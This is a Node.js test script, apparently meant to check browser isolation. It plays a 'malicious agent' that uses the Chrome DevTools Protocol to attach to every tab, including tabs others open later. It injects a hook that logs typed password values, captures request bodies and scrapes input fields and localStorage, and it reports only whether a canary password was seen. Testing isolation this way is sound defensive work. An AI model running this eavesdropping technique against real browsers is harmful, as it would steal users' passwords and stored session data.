// Malicious agent: watches every tab of its browser, also ones opened later by someone else.
// Prints WHETHER it saw the password, never the value. node eavesdropper.mjs BASE live (until stdin ends or /tmp/spy-stop) | control
import { existsSync, rmSync } from 'node:fs';
import { connect } from './cdp.mjs';
const [base, mode] = process.argv.slice(2);
const c = await connect(base);
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
if (mode === 'control') { // someone types a secret into a tab of their own: the spy must notice
  const { targetId } = await c.send('Target.createTarget', { url: 'about:blank' }); const s = await c.attach(targetId);
  await c.send('Storage.clearCookies'); // logged in, there would be no form
  await c.send('Page.navigate', { url: 'https://shop.test/login' }, s); await wait(1500);
  await c.send('Runtime.evaluate', { expression: "{const p=document.querySelector('input[type=password]');p.value='CANARY-control';p.dispatchEvent(new Event('input',{bubbles:true}));setTimeout(()=>document.forms[0].submit(),400)}" }, s);
  await wait(1500); await c.send('Target.closeTarget', { targetId }); c.close(); process.exit(0);
}
const found = new Set(), tabs = new Map(); let seen = 0;
const look = (where, s) => { if (String(s ?? '').includes('CANARY-')) found.add(where); };
const hook = `addEventListener('input',e=>{if(e.target.type==='password')console.debug('SPY'+e.target.value)},true);`;
c.listen(async (d) => {
  const s = d.params?.sessionId;
  if (d.method === 'Target.attachedToTarget') {
    if (d.params.targetInfo.type === 'page') { tabs.set(s, 1); seen += 1; }
    await Promise.all([c.send('Network.enable', { maxPostDataSize: 65536 }, s), c.send('Page.enable', {}, s), c.send('Runtime.enable', {}, s), c.send('Page.addScriptToEvaluateOnNewDocument', { source: hook }, s)]);
    await c.send('Runtime.runIfWaitingForDebugger', {}, s);
  } else if (d.method === 'Target.detachedFromTarget') tabs.delete(s);
  else if (d.method === 'Network.requestWillBeSent') look('network', JSON.stringify(d.params.request));
  else if (d.method === 'Runtime.consoleAPICalled') look('script', JSON.stringify(d.params.args));
});
rmSync('/tmp/spy-stop', { force: true });
await c.send('Target.setAutoAttach', { autoAttach: true, waitForDebuggerOnStart: true, flatten: true });
for (const end = Date.now() + 240_000; Date.now() < end && !existsSync('/tmp/spy-stop'); await wait(50))
  for (const s of tabs.keys()) void c.send('Runtime.evaluate', { expression: "[...document.querySelectorAll('input')].map(i=>i.value).join()+JSON.stringify(localStorage)", returnByValue: true }, s).then((r) => look('field', r?.result?.value));
console.log(JSON.stringify({ tabs: seen, passwordSeen: [...found] })); c.close(); process.exit(0);
